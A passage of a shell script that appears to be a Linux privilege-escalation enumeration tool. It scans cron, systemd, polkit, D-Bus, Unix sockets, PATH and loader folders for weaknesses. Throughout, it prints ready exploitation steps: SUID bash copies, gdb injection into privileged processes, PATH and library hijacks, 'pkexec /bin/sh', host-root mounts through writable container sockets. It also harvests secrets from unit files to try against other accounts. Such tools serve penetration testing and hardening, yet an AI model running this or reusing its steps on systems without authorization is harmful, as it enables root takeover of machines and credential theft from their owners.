      case $1 in none|'') ;; *) hi 'capability.conf' "capability.conf gives $1 to $cu at login (pam_cap in: ${pc:-no pam file}): log in again (su $me, ssh) and the shell holds it: $(caphint "$1" python3)";; esac
    else mid "capability.conf gives $1 to $cu at login: take that account"; fi
  done
fi
# services that give capabilities to an account that is not root, and running processes that hold some
for u in /etc/systemd/system/*.service /lib/systemd/system/*.service /usr/lib/systemd/system/*.service; do
  [ -f "$u" ] || continue
  ac=$(sed -n 's/^AmbientCapabilities=//p' "$u" 2>/dev/null | head -1); [ -n "$ac" ] || continue
  su=$(sed -n 's/^User=//p' "$u" | head -1); case $su in ''|root|0) continue;; esac
  printf '%s\n' "$ac" | grep -qiE "$STRONGCAP" && mid "unit ${u##*/} gives $ac to the account $su: a shell as $su holds them"
done
for p in /proc/[0-9]*; do
  [ -r "$p/status" ] || continue
  pu=$(awk '/^Uid:/ {print $2}' "$p/status" 2>/dev/null); [ -n "$pu" ] && [ "$pu" != 0 ] || continue
  pe=$(awk '/^CapEff:/ {print $2}' "$p/status" 2>/dev/null); [ -n "$pe" ] && [ "$pe" != 0000000000000000 ] || continue
  pn=$(capdec "$pe"); printf '%s\n' "$pn" | grep -qE "$STRONGCAP" || continue
  pc=$(tr '\000' ' ' < "$p/cmdline" 2>/dev/null | cut -c1-120)
  if [ "$pu" = "$myuid" ] && [ "$(cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null)" = 0 ]; then hi 'Process with capabilities' "your process ${p#/proc/} holds $pn and ptrace_scope is 0: gdb -p ${p#/proc/}, call system(...) ($pc)"
  else mid "process ${p#/proc/} of uid $pu holds $pn: $pc"; fi
done 2>/dev/null | awk '!s[$0]++' | cap 10

# every absolute path in a text goes through chk
pin() { printf '%s\n' "$1" | grep -oE '(^|[^[:alnum:]_.$~*-])/[A-Za-z0-9_.+-]+(/[A-Za-z0-9_.+-]+)*' | sed 's/^[^/]*//' | sort -u | while read -r q; do chk "$q" "$2" </dev/null; done; }

sec "5. Cron, anacron, incron, at"
CR=$(printf '\r')
# a copy that keeps mode bits (cp -a, rsync -a, tar -p, pg_basebackup) from a folder you can write: a SUID file of yours
# comes out owned by root with its bit still set
keepmode() {   # keepmode LINE CONTEXT
  printf '%s\n' "$1" | grep -qE '(^|[[:space:];&|(/])(pg_basebackup|cp[[:space:]][^|;&]*(-[A-Za-z]*[ap][A-Za-z]*|--preserve|--archive)|rsync[[:space:]][^|;&]*(-[A-Za-z]*[ap][A-Za-z]*|--perms|--archive)|tar[[:space:]][^|;&]*(-?[A-Za-z]*p[A-Za-z]*[[:space:]]|--preserve)|cpio[[:space:]][^|;&]*-[A-Za-z]*p|install[[:space:]][^|;&]*-[A-Za-z]*p)' || return
  kp=$(printf '%s\n' "$1" | grep -oE '(^|[[:space:]=])/[A-Za-z0-9_.+-]+(/[A-Za-z0-9_.+-]*)*' | sed 's/^[[:space:]=]*//')
  case $1 in *pg_basebackup*) kp="$kp $(ls -d /var/lib/postgresql/*/main /var/lib/pgsql/data /var/lib/pgsql/*/data 2>/dev/null)";; esac
  kt=$(printf '%s\n' $kp | tail -1)
  for q in $kp; do
    q=${q%/.}; q=${q%/}; [ -n "$q" ] && [ "$q" != "$kt" ] && [ -d "$q" ] && [ -w "$q" ] && [ "$myuid" != 0 ] || continue
    mo=$(awk -v t="$kt" 'index(t "/", $2 "/") == 1 && length($2) >= l {l = length($2); o = $4} END {print o}' /proc/mounts 2>/dev/null)
    case $mo in *nosuid*) mid "$2: copies $q, which you can write, keeping mode bits, but $kt is on a nosuid mount: $1";;
      *) hi 'Copy keeps mode bits' "$2: copies $q, which you can write, keeping mode bits: cp /bin/bash $q/b; chmod 6755 $q/b, wait, then run the copy under $kt with -p  ($1)";; esac
  done
}
# one job line: a password on it, a wildcard, a copy that keeps modes, every path it names
jobchk() {   # jobchk COMMAND CONTEXT HOME
  csec "$2" "$1"
  wcl "$1" "$2" "$3" </dev/null
  keepmode "$1" "$2"
  pin "$1" "$2"
}
uhome() { awk -F: -v u="$1" '$1 == u {print $6}' /etc/passwd 2>/dev/null; }
for f in /etc/crontab /etc/anacrontab /etc/cron.d/* /var/spool/cron/* /var/spool/cron/crontabs/* /etc/incron.d/* /var/spool/incron/* /var/spool/fcron/*; do
  [ -f "$f" ] && [ -r "$f" ] || continue
  b=${f##*/}
  # a carriage return hides what follows it from cat: cron runs a job line up to the newline (Debian cron runs
  # "job #<CR>#comment", and does not run "#comment<CR>job": tested on cron 3.0pl1)
  grep -n "$CR" "$f" 2>/dev/null | cap 5 | while read -r l; do
    case ${l#*:} in [[:space:]]*'#'*|'#'*) mid "carriage return in a comment line of $f (cron skips the whole line): $(printf '%s' "$l" | tr "$CR" '|')";;
      *) mid "cron job in $f hides text behind a carriage return (cat shows only the part after it): $(printf '%s' "$l" | tr "$CR" '|')";; esac
  done
  jobs=$(tr "$CR" '\n' < "$f" 2>/dev/null | grep -vE '^[[:space:]]*(#|$)')
  case $f in /etc/cron.d/*) { inlist "$b" "$CRON_OK" || owned "$f"; } && { pin "$(printf '%s\n' "$jobs" | awk '{$1 = $2 = $3 = $4 = $5 = ""; print}')" "cron $f"; continue; };; esac
  own=$(printf '%s\n' "$jobs" | grep -vE 'run-parts|anacron|^[A-Z_]+=')
  [ -n "$own" ] && { mid "jobs in $f:"; printf '%s\n' "$own" | ind; }
  # field of the command: the system crontab and cron.d name a user in field 6, a user crontab does not
  case $f in /etc/crontab|/etc/cron.d/*) uf=6;; /etc/anacrontab) uf=0;; *) uf=5;; esac
  printf '%s\n' "$jobs" | grep -vE '^[A-Z_]+=' | while read -r l; do
    case $l in @*) set -f; set -- $l; set +f; shift; [ "$uf" = 6 ] && { ju=$1; shift; } || ju=$b; jc=$*;;
      *) if [ "$uf" = 0 ]; then ju=root; jc=$(printf '%s\n' "$l" | awk '{$1 = $2 = $3 = ""; print}')
         else ju=$(printf '%s\n' "$l" | awk -v n="$uf" '{print (n == 6 ? $6 : "")}'); [ -n "$ju" ] || ju=$b
           jc=$(printf '%s\n' "$l" | awk -v n="$uf" '{for (i = 1; i <= n; i++) $i = ""; print}'); fi;;
    esac
    jobchk "$jc" "cron $f ($ju)" "$(uhome "$ju")"
    printf '%s\n' "$jc" | tr ';&|' '\n\n\n' | awk '{print $1}' | grep -vE '^(/|[.]|$|cd$|echo$|test$|\[$|exit$|export$|set$|true$|false$|read$|printf$|:$|[A-Za-z_]+=)' >> "$W/cbare"
  done
  cb=$(sort -u "$W/cbare" 2>/dev/null | tr '\n' ' '); : > "$W/cbare"
  printf '%s\n' "$jobs" | sed -n 's/^PATH=//p' | tr ':' '\n' | while read -r d; do
    [ -n "$d" ] && [ -d "$d" ] && [ -w "$d" ] && [ "$myuid" != 0 ] && hi 'Cron PATH hijack' "cron PATH in $f holds $d, which you can write: plant a command the jobs or their scripts call by bare name${cb:+ (the jobs call: $cb)}"
  done
done
for d in /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly /etc/periodic/15min /etc/periodic/hourly /etc/periodic/daily /etc/periodic/weekly /etc/periodic/monthly; do
  [ -d "$d" ] || continue
  [ -w "$d" ] && [ "$myuid" != 0 ] && hi 'Writable cron folder' "you can write $d: root runs every program there (run-parts: name of letters, digits, _ and - only, no dot; chmod +x)"
  for f in "$d"/*; do
    [ -f "$f" ] || continue
    inlist "${f##*/}" "$CRON_OK" || owned "$f" || mid "cron script that no package owns: $(ls -ld "$f" 2>/dev/null)"
    chk "$f" "cron script"
  done
done
[ -d /etc/cron.d ] && [ -w /etc/cron.d ] && [ "$myuid" != 0 ] && mid "you can write /etc/cron.d: cron wants each file there owned by root and not writable by others (a file you create is skipped), look for a root program that copies files there"
for f in /var/spool/cron/atjobs/* /var/spool/at/* /var/spool/atjobs/*; do
  [ -f "$f" ] && [ -r "$f" ] && [ ! -O "$f" ] || continue
  mid "at job you can read: $f ($(ls -ld "$f" | awk '{print $3}'))"; tail -3 "$f" | cut -c1-160 | ind
  jobchk "$(tail -5 "$f")" "at job $f" ""
done
for f in /home/*/.config/systemd/user/*.timer /home/*/.config/systemd/user/*.service; do
  [ -f "$f" ] && [ -r "$f" ] && [ ! -O "$f" ] || continue
  mid "user unit of another account: $f"; pin "$(grep -E '^Exec' "$f")" "user unit $f"
done
ct=$(crontab -l 2>/dev/null | grep -vE '^[[:space:]]*(#|$)'); [ -n "$ct" ] && { det "your own crontab:"; printf '%s\n' "$ct" | dind; }
have incrontab && { it=$(incrontab -l 2>/dev/null); [ -n "$it" ] && { mid "your incrontab:"; printf '%s\n' "$it" | ind; }; }
have atq && { aq=$(atq 2>/dev/null); [ -n "$aq" ] && { inf "at queue:"; printf '%s\n' "$aq" | ind; }; }
det "a cron that only root can read shows up in the process watch at the end"

sec "6. systemd units, timers, boot scripts, sockets"
TIMERS_OK="anacron apt-daily apt-daily-upgrade dpkg-db-backup e2scrub_all exim4-base fstrim fwupd-refresh geoipupdate logrotate man-db mlocate motd-news phpsessionclean plocate-updatedb snapd.refresh snapd.snap-repair systemd-tmpfiles-clean ua-license-check ua-messaging ua-timer ureadahead-stop update-notifier-download update-notifier-motd apport-autoreport sysstat-collect sysstat-summary certbot dnf-makecache raid-check mdcheck_start mdcheck_continue mdmonitor-oneshot xfs_scrub_all unbound-anchor systemd-sysupdate systemd-sysupdate-reboot snap.certbot.renew podman-auto-update shadow"
UDIRS='/etc/systemd/system /run/systemd/system /usr/local/lib/systemd/system /lib/systemd/system /usr/lib/systemd/system'
# the PATH a service gets: its own Environment=PATH=, else the manager's
SDP=$(systemctl show-environment 2>/dev/null | sed -n 's/^PATH=//p'); [ -n "$SDP" ] || SDP=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
# pathwin PATH NAME: the first folder of PATH where you can put NAME before the real one is found
pathwin() {
  for pd in $(printf '%s' "$1" | tr ':' ' '); do
    [ -e "$pd/$2" ] && return 1
    if [ -d "$pd" ]; then [ -w "$pd" ] && { printf '%s' "$pd"; return 0; }
    else pp=${pd%/*}; [ -d "${pp:-/}" ] && [ -w "${pp:-/}" ] && { printf '%s' "$pd"; return 0; }; fi
  done
  return 1
}
# secrets in Environment= lines and in readable EnvironmentFile= files
SECKEY='[A-Za-z0-9_]*(PASS|PWD|SECRET|TOKEN|API_?KEY|AUTH|CRED)[A-Za-z0-9_]*'
usec() {   # usec UNITFILE
  grep -hoE "^Environment=.*$SECKEY=[^ \"]+" "$1" 2>/dev/null | head -2 | while read -r l; do hi 'Secret in a systemd unit' "secret in the unit $1: $(printf '%s' "$l" | cut -c1-200)  -> try it for the web app and every account"; cand "the unit $1" "${l##*=}"; done
  for ef in $(sed -n 's/^EnvironmentFile=-\{0,1\}//p' "$1" 2>/dev/null); do
    [ -f "$ef" ] && [ -r "$ef" ] || continue
    grep -hE "^[[:space:]]*(export[[:space:]]+)?$SECKEY=[^[:space:]]" "$ef" 2>/dev/null | head -3 | while read -r l; do hi 'Secret in a systemd unit' "secret in $ef (EnvironmentFile of $1): $(printf '%s' "$l" | cut -c1-160)"; cand "$ef" "${l##*=}"; done
  done
}
for d in /etc/systemd/system /etc/systemd/user /run/systemd/system /usr/local/lib/systemd/system; do
  [ -d "$d" ] || continue
  [ -w "$d" ] && [ "$myuid" != 0 ] && hi 'Writable systemd unit' "you can write the unit folder $d: add a service and wait for a reboot or a restart you can trigger"
  T 30 find "$d" -type f \( -name '*.service' -o -name '*.timer' -o -name '*.socket' -o -name '*.path' -o -name '*.conf' \) 2>/dev/null | while read -r u; do
    owned "$u" && { [ -w "$u" ] && [ "$myuid" != 0 ] && hi 'Writable systemd unit' "you can write the unit $u"; continue; }
    usec "$u"
    ex=$(grep -E '^(Exec[A-Za-z]*|EnvironmentFile|WorkingDirectory|User|OnCalendar|OnBootSec|OnUnitActiveSec|ListenStream|PathChanged|Environment)=' "$u" 2>/dev/null)
    # a left-over unit: its ExecStart program does not exist and you cannot create it, so it runs nothing
    es=$(printf '%s\n' "$ex" | sed -n 's/^ExecStart=[-@+!:]*//p' | awk '{print $1}')
    dead=0; [ -n "$es" ] && dead=1
    for c in $es; do case $c in /*) [ -e "$c" ] && dead=0; [ -d "${c%/*}" ] && [ -w "${c%/*}" ] && dead=0;; *) dead=0;; esac; done
    [ "$dead" = 1 ] && { det "local unit $u is a left-over: $es does not exist and you cannot create it"; continue; }
    mid "local unit $u:"; printf '%s\n' "$ex" | ind
    up=$(sed -n 's/^Environment=.*PATH=\([^ "]*\).*/\1/p' "$u" | head -1); [ -n "$up" ] || up=$SDP
    # the unit PATH reaches bare commands of sh -c lines and of every script the unit starts
    [ "$myuid" != 0 ] && for pd in $(printf '%s' "$up" | tr ':' ' '); do [ -d "$pd" ] && [ -w "$pd" ] && hi 'systemd PATH hijack' "the PATH of unit ${u##*/} holds $pd, which you can write: a bare command in its sh -c line or its script runs your file"; done
    printf '%s\n' "$ex" | sed -n 's/^Exec[A-Za-z]*=[-@+!:]*//p' | while read -r c; do
      # an empty ExecStart= only clears the list of the unit it overrides
      [ -n "$c" ] || continue
      # sh -c 'cmd ...' and env cmd: the command inside counts
      ic=$(printf '%s\n' "$c" | sed -nE "s/^[^ ]*(sh|bash|dash) -[a-z]*c [\"']?([^ \"';&|]*).*/\2/p")
      [ -n "$ic" ] || ic=$(printf '%s\n' "$c" | sed -n 's/^[^ ]*\/env \([^ =]*\)\( .*\)\{0,1\}$/\1/p')
      for w in "${c%% *}" $ic; do
        case $w in /*|'') continue;; esac
        # systemd finds a bare ExecStart program in a fixed path; a shell or env uses the unit PATH
        if [ "$w" = "${c%% *}" ]; then sp=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; else sp=$up; fi
        pw=$(pathwin "$sp" "$w") && [ "$myuid" != 0 ] && hi 'systemd PATH hijack' "unit ${u##*/} runs $w without a path and you can write $pw, which comes first in its PATH: plant $pw/$w"
        [ -n "$pw" ] || det "unit ${u##*/} runs $w without a path (PATH $sp, no folder you can write before it)"
      done
    done
    pin "$(printf '%s\n' "$ex" | grep -vE '^(User|On[A-Za-z]*|ListenStream)=')" "unit ${u##*/}"
  done
done
# a socket whose service unit is missing: a unit folder you can write gets the service, a connection starts it as root
for su in $(for d in $UDIRS; do ls "$d"/*.socket 2>/dev/null; done | sort -u); do
  sv=$(sed -n 's/^Service=//p' "$su" 2>/dev/null | head -1); [ -n "$sv" ] || { sv=${su##*/}; sv=${sv%.socket}.service; }
  case $sv in *@*) continue;; esac
  grep -qE '^Accept=(yes|true|1)' "$su" 2>/dev/null && continue
  fnd=0; for d in $UDIRS; do [ -e "$d/$sv" ] && fnd=1; done; [ "$fnd" = 1 ] && continue
  wd=; for d in $UDIRS; do [ -d "$d" ] && [ -w "$d" ] && { wd=$d; break; }; done
  if [ -n "$wd" ] && [ "$myuid" != 0 ]; then hi 'systemd socket unit' "socket unit $su names $sv, which does not exist, and you can write $wd: create $wd/$sv, then connect to $(sed -n 's/^Listen[A-Za-z]*=//p' "$su" | head -1)"
  else mid "socket unit $su names $sv, which does not exist (needs a unit folder you can write)"; fi
done
if have systemctl; then
  T 15 systemctl list-timers --all --no-pager --no-legend 2>/dev/null | awk '{for (i = 1; i <= NF; i++) if ($i ~ /[.]timer$/) print $i, $(i + 1)}' | while read -r t s; do
    uf=; for d in /etc/systemd/system /usr/lib/systemd/system /lib/systemd/system; do [ -f "$d/$t" ] && { uf=$d/$t; break; }; done
    inlist "${t%.timer}" "$TIMERS_OK" || { [ -n "$uf" ] && owned "$uf"; } || case $t in systemd-*) ;; *) mid "timer $t starts $s: $(T 5 systemctl show "$s" -p ExecStart --no-pager 2>/dev/null | sed -n 's/.*argv\[\]=\([^;]*\);.*/\1/p')";; esac
  done
  # vendor units: only whether the program they start can be replaced, and secrets in their Environment lines
  for d in /lib/systemd/system /usr/lib/systemd/system; do
    [ -d "$d" ] && [ ! -L "$d" ] || continue
    grep -lE "^Environment=.*$SECKEY=" "$d"/*.service 2>/dev/null | while read -r u; do usec "$u"; done
    grep -hE '^Exec(Start|StartPre|StartPost|Stop|Reload)=' "$d"/*.service 2>/dev/null | sed 's/^Exec[A-Za-z]*=[-@+!:]*//' | awk '{print $1}' | sort -u | while read -r c; do
      case $c in /*) ;; *) continue;; esac
      [ "$myuid" != 0 ] || continue
      if [ -e "$c" ]; then [ -w "$c" ] && hi 'Writable service program' "a systemd service starts $c, which you can write"; else dd=${c%/*}; [ -d "$dd" ] && [ -w "$dd" ] && hi 'Writable service program' "a systemd service starts the missing $c and you can write $dd"; fi
    done
  done
fi
# D-Bus system services and policies that no package owns: a root service that takes your input
if [ "$PKG" = 1 ]; then
  for f in /usr/share/dbus-1/system-services/*.service /usr/local/share/dbus-1/system-services/*.service /etc/dbus-1/system.d/*.conf /usr/share/dbus-1/system.d/*.conf; do
    [ -f "$f" ] || continue; owned "$f" && continue
    # a policy that lets you (your account, a group of yours, or everyone) send to a name a root service owns
    dn=$(awk -v me="$me" -v gs=" $mygroups " '
      /<policy/ { ok = ($0 ~ ("user=\"" me "\"")) || ($0 ~ /context="default"/); if (match($0, /group="[^"]*"/)) { g = substr($0, RSTART + 7, RLENGTH - 8); if (index(gs, " " g " ")) ok = 1 } }
      /<\/policy>/ { ok = 0 }
      ok && /<allow[^>]*send_destination=/ { s = $0; sub(/.*send_destination="/, "", s); sub(/".*/, "", s); print s }' "$f" 2>/dev/null | sort -u | tr '\n' ' ')
    if [ -n "$dn" ]; then hi 'D-Bus root service' "D-Bus policy $f lets $me call $dn(a root service that no package owns): busctl introspect <name> <path>, look for a method that takes a string (command injection)"
    else mid "D-Bus system service or policy that no package owns: $f (busctl list, busctl introspect <name> <path>)"; fi
    grep -E '^(Name|Exec|User)=|<(allow|policy)' "$f" 2>/dev/null | cut -c1-160 | cap 8 | ind
    pin "$(grep -E '^Exec=' "$f" 2>/dev/null)" "D-Bus service" </dev/null
  done
fi
have logid && { lv=$(T 3 logid --version 2>&1 | grep -oE '[0-9]+[.][0-9]+[.][0-9]+' | head -1); [ -n "$lv" ] && vlt "$lv" 0.3.5 && ker "logiops $lv: D-Bus reconfiguration CVE-2024-45752"; }
# polkit: a rule that says yes to you, and pkexec that runs without asking
for f in /etc/polkit-1/rules.d/*.rules /usr/share/polkit-1/rules.d/*.rules; do
  [ -f "$f" ] && [ -r "$f" ] || continue; owned "$f" && continue
  if grep -qE "user *== *[\"']$me[\"']|isInGroup\([\"']($MYGRX)[\"']\)" "$f" 2>/dev/null && grep -q 'Result.YES' "$f" 2>/dev/null; then
    hi 'polkit rule' "polkit rule $f says YES for $me or a group of yours: $(grep -oE 'action.id *== *"[^"]*"' "$f" | head -3 | tr '\n' ' ') (pkexec, systemctl, busctl without a password)"
  else mid "polkit rule that no package owns: $f"; fi
  grep -vE '^[[:space:]]*(//|$)' "$f" | cut -c1-140 | cap 8 | ind
done
for f in /etc/polkit-1/localauthority/*/*.pkla /var/lib/polkit-1/localauthority/*/*.pkla /etc/polkit-1/localauthority.conf.d/*.conf; do
  [ -f "$f" ] && [ -r "$f" ] || continue
  if grep -qE "unix-user:$me([;[:space:]]|\$)|unix-group:($MYGRX)([;[:space:]]|\$)|AdminIdentities=.*unix-group:($MYGRX)" "$f" 2>/dev/null; then
    if grep -qE '^Result(Any|Active|Inactive)=yes' "$f"; then hi 'polkit rule' "polkit local authority $f gives yes to $me or a group of yours: $(grep -E '^Action=' "$f" | head -2 | tr '\n' ' ')"
    else mid "polkit names $me or a group of yours in $f (admin identity: pkexec asks your password, not root's)"; fi
  fi
done
# rule folders you cannot read: a rule there may say yes to you. The test is yours to type: the script does not start pkexec
if have pkexec && [ "$myuid" != 0 ]; then
  pr=; for d in /etc/polkit-1/rules.d /usr/share/polkit-1/rules.d /etc/polkit-1/localauthority /var/lib/polkit-1/localauthority; do [ -d "$d" ] && [ ! -r "$d" ] && pr="$pr $d"; done
  [ -n "$pr" ] && mid "polkit rules you cannot read (${pr# }): a rule there may say yes to you. Test by hand: pkexec --disable-internal-agent /bin/true; echo \$?  (0 means pkexec runs as root without a password: pkexec /bin/sh)"
fi
for f in /etc/rc.local /etc/rc.d/rc.local; do [ -f "$f" ] && { mid "boot script $f:"; grep -vE '^[[:space:]]*(#|$)' "$f" 2>/dev/null | ind; chk "$f" "boot script"; }; done
# other places root starts programs from: init scripts, Upstart, runit, OpenRC, supervisor, login and network hooks
for f in /etc/init.d/* /etc/rc.d/init.d/* /etc/init/*.conf /etc/inittab /etc/sv/*/run /etc/service/*/run /etc/s6*/*/run /etc/local.d/*.start \
         /etc/supervisor/conf.d/*.conf /etc/supervisor/supervisord.conf /etc/supervisord.conf /etc/supervisord.d/*.ini /etc/monit/conf.d/* /etc/monitrc /etc/monit/monitrc \
         /etc/update-motd.d/* /etc/NetworkManager/dispatcher.d/* /etc/network/if-up.d/* /etc/network/if-pre-up.d/* /etc/ppp/ip-up.d/* /etc/udev/rules.d/*.rules \
         /etc/apt/apt.conf.d/* /etc/xinetd.d/* /etc/inetd.conf /etc/xdg/autostart/*.desktop /root/.pm2/dump.pm2; do
  [ -f "$f" ] && [ -r "$f" ] || continue
  [ -w "$f" ] && [ "$myuid" != 0 ] && { case $f in
      /etc/update-motd.d/*) hi 'Writable update-motd.d' "you can write $f: it runs as root at every SSH login (log in again)";;
      /etc/apt/apt.conf.d/*) hi 'Writable apt hook' "you can write $f: APT::Update::Pre-Invoke {\"cmd\"}; runs as root at the next apt update (a root cron or a sudo apt rule)";;
      /etc/udev/rules.d/*) hi 'Writable udev rule' "you can write $f: RUN+=\"/path/cmd\" runs as root when a device event comes";;
      *) hi 'Writable start script' "you can write $f: root starts it (boot, service start, login or network event)";; esac; }
  owned "$f" && continue
  case $f in
    */supervisor*|*supervisord*) grep -E '^(command|user|environment)=' "$f" | while read -r l; do csec "supervisor $f" "$l"; done
      mid "supervisor program that no package owns: $f"; grep -E '^(\[program|command|user|directory)' "$f" | cut -c1-140 | ind
      pin "$(sed -n 's/^command=//p' "$f")" "supervisor $f";;
    /etc/udev/rules.d/*) r=$(grep -oE 'RUN\+?="[^"]*"' "$f" | head -3); [ -n "$r" ] && { mid "udev rule that no package owns runs: $r ($f)"; pin "$r" "udev rule"; };;
    /etc/apt/apt.conf.d/*) r=$(grep -E 'Invoke|Post-Invoke|Pre-Install-Pkgs' "$f" | head -3); [ -n "$r" ] && { mid "apt hook that no package owns in $f: $r"; pin "$r" "apt hook"; };;
    /etc/xinetd.d/*|/etc/inetd.conf) r=$(grep -E '^[[:space:]]*(server|user|disable)|^[a-z].*(tcp|udp)' "$f" | head -4 | tr '\n' ' '); [ -n "$r" ] && { mid "inetd service in $f: $r"; pin "$r" "inetd $f"; };;
    *) mid "start script that no package owns: $(ls -ld "$f" 2>/dev/null)"; chk "$f" "start script";;
  esac
done
SOCK_OK='/systemd/|/dbus/system_bus_socket|/snapd(-snap)?[.]socket|/avahi-daemon/|/cups/cups[.]sock|/nscd/|/rpcbind[.]sock|/acpid|/[.]X11-unix/|/[.]ICE-unix/|/[.]s[.]PGSQL|mysqld?[.]sock|/uuidd/|/pcscd/|/lvm/|/udev/|/sdp$|/gnupg/|/irqbalance|/zabbix|/user/'"$myuid"'/|/[.]font-unix/|/chrony|/sssd|/wpa_supplicant|/NetworkManager|/vmware/guestServicePipe|/multipathd|/iscsid|/polkit/agent-helper[.]socket|/ssh-unix-local/|/pipewire|/pulse/|/gdm3?/|/lightdm/'
T 60 find /run /var/run /tmp /var/tmp /dev/shm /var/lib /opt /srv /home -type s 2>/dev/null | sort -u | while read -r s; do
  [ -w "$s" ] && [ "$myuid" != 0 ] || continue
  case $s in
    *docker.sock|*containerd.sock|*crio.sock|*podman.sock|*lxd/unix.socket|*incus/unix.socket)
      hi 'Container socket' "you can write the container socket $s: run a container that mounts the host /$(have docker || printf ' (no docker client: curl --unix-socket %s http://localhost/images/json, then POST /containers/create with Binds ["/:/host"], /start, /exec)' "$s")$(case $s in *containerd.sock) printf ' (ctr -a %s run --mount type=bind,src=/,dst=/host,options=rbind)' "$s";; esac)";;
    *tmux-*|*screen/S-*|*ssh-*/agent.*|*agent.[0-9]*) [ -O "$s" ] || hi 'Session socket of another user' "session or agent socket of another user is open to you: $(ls -ld "$s" 2>/dev/null)";;
    *) printf '%s\n' "$s" | grep -qE "$SOCK_OK" && continue
      # an HTTP API answers on it, and a root program that no package owns may listen on it
      ha=; have curl && ha=$(T 3 curl -s -m 2 -i --unix-socket "$s" http://localhost/ 2>/dev/null | head -1 | tr -d '\r')
      so=$(ls -ld "$s" 2>/dev/null | awk '{print $3}')
      lp=$(grep -rlsF "$s" /etc/systemd/system /usr/local/bin /usr/local/sbin /opt /srv 2>/dev/null | head -3 | while read -r x; do owned "$x" || printf '%s ' "$x"; done)
      if [ "$so" = root ] && [ -n "$lp" ]; then hi 'Writable Unix socket' "writable Unix socket of root $s, named by $lp(no package owns it): read that program, then talk to it (nc -U $s, socat - UNIX-CONNECT:$s)${ha:+  HTTP: $ha}"
      else mid "writable Unix socket: $(ls -ld "$s" 2>/dev/null)  (talk to it: nc -U, curl --unix-socket)${ha:+  HTTP: $ha}"; fi;;
  esac
done
# abstract sockets have no file and no permission: anyone may connect
have ss && ss -xl 2>/dev/null | awk '{for (i = 1; i <= NF; i++) if ($i ~ /^@/) print $i}' | grep -vE '^@(/org/freedesktop|/tmp/[.]X11-unix|/tmp/[.]ICE|/tmp/dbus|/var/run/|/run/|/home/|[0-9a-f]{16}|.*systemd|.*dbus|.*snapd|.*containerd|.*ubuntu|isc-|.*X11|.*ICE)' | sort -u | cap 8 > "$W/abs"
[ -s "$W/abs" ] && { mid "abstract Unix sockets (no file, no permission check: socat - ABSTRACT-CONNECT:<name>):"; ind < "$W/abs"; }

sec "7. PATH"
printf '%s\n' "$PATH" | tr ':' '\n' | sort -u | while read -r d; do
  case $d in ''|.|./*|[!/]*) mid "PATH holds a relative entry: '$d'";; esac
done
# folders of the PATH that root, cron, systemd and login shells use
RP="/usr/local/sbin /usr/local/bin /usr/sbin /usr/bin /sbin /bin $(sed -n 's/^PATH=//p' /etc/crontab /etc/environment 2>/dev/null | tr -d '"' | tr ':' ' ') $(sed -n 's/^ENV_S\{0,1\}U\{0,1\}PATH[[:space:]]*PATH=//p' /etc/login.defs 2>/dev/null | tr ':' ' ') $(printf '%s' "$SDP" | tr ':' ' ') $(cat /etc/profile /etc/profile.d/*.sh /etc/bash.bashrc 2>/dev/null | sed -n 's/^[[:space:]]*\(export[[:space:]]\{1,\}\)\{0,1\}PATH=["]\{0,1\}\([^"]*\)["]\{0,1\}.*/\2/p' | tr ':' ' ' | tr ' ' '\n' | grep '^/' | tr '\n' ' ')"
for d in $(printf '%s\n' $RP | sort -u); do
  [ "$myuid" != 0 ] || break
  if [ -d "$d" ]; then [ -w "$d" ] && hi 'Writable PATH folder' "you can write $d, a folder in root's PATH: plant a command that a root job or script calls by bare name"
  else e=${d%/*}; [ -d "${e:-/}" ] && [ -w "${e:-/}" ] && hi 'Writable PATH folder' "$d is in root's PATH, does not exist, and you can write ${e:-/}: create it and plant commands"; fi
done
# your own PATH: a folder you can write that comes before the system folders catches what you or a sudo with kept PATH run
for d in $(printf '%s' "$PATH" | tr ':' ' '); do
  case " $RP " in *" $d "*) continue;; esac
  [ "$myuid" != 0 ] && [ -d "$d" ] && [ -w "$d" ] && [ ! -O "$d" ] && mid "your PATH holds $d, which another account owns and you can write"
done

sec "8. Libraries and interpreters"
[ -e /etc/ld.so.preload ] && { mid "/etc/ld.so.preload exists: $(cat /etc/ld.so.preload 2>/dev/null | tr '\n' ' ')"; pin "$(cat /etc/ld.so.preload 2>/dev/null)" "ld.so.preload"; }
# the loader configuration: a file or folder you can write adds your library folder for every program
for f in /etc/ld.so.conf /etc/ld.so.conf.d /etc/ld.so.conf.d/* /etc/ld.so.preload /etc/ld.so.cache /etc/tunables.conf; do
  [ -e "$f" ] && [ -w "$f" ] && [ "$myuid" != 0 ] && hi 'Writable ld.so.preload' "you can write $f: point the loader at a folder of yours (or name a library in ld.so.preload), every root program loads it"
done
[ ! -e /etc/ld.so.preload ] && [ -w /etc ] && [ "$myuid" != 0 ] && hi 'Writable ld.so.preload' "you can create /etc/ld.so.preload: a library named there loads into every program, SUID ones too"
for d in $(cat /etc/ld.so.conf /etc/ld.so.conf.d/*.conf 2>/dev/null | grep '^/'); do
  [ "$myuid" != 0 ] || break
  if [ -d "$d" ]; then
    [ -w "$d" ] && hi 'Writable library folder' "library folder $d (ld.so.conf) is writable by you: drop a library a root program loads (a glibc-hwcaps subfolder comes first)"
    case $d in /lib*|/usr/lib*|/usr/local/lib*) ;; *) mid "ld.so.conf names $d, which is not a system library folder: $(ls -ld "$d" 2>/dev/null)";; esac
  else e=${d%/*}; [ -d "${e:-/}" ] && [ -w "${e:-/}" ] && hi 'Writable library folder' "ld.so.conf names $d, which does not exist, and you can write ${e:-/}: create it with a library a root program loads"; fi
done
GLV=$(ldd --version 2>/dev/null | awk 'NR == 1 {print $NF}')
env | grep -E '^(LD_|PYTHONPATH|PERL5|RUBY|NODE_)' | while read -r l; do inf "environment: $l"; done
for py in python3 python python2; do
  have "$py" || continue
  "$py" -c 'import sys; print("\n".join(sys.path))' 2>/dev/null | while read -r d; do
    [ -n "$d" ] && [ -d "$d" ] && [ -w "$d" ] && [ "$myuid" != 0 ] && case $d in "$HOME"/*|"$PWD") ;; *) hi 'Python module hijack' "$py imports from $d, which you can write: plant a module that a root script imports (a .pth file there runs at every start)";; esac
  done
done
# cached bytecode: a __pycache__ you can write next to a module that root imports
SYSP=$( { python3 -c 'import sys; print("\n".join(sys.path))' 2>/dev/null; python -c 'import sys; print("\n".join(sys.path))' 2>/dev/null; } | grep '^/' | sort -u)
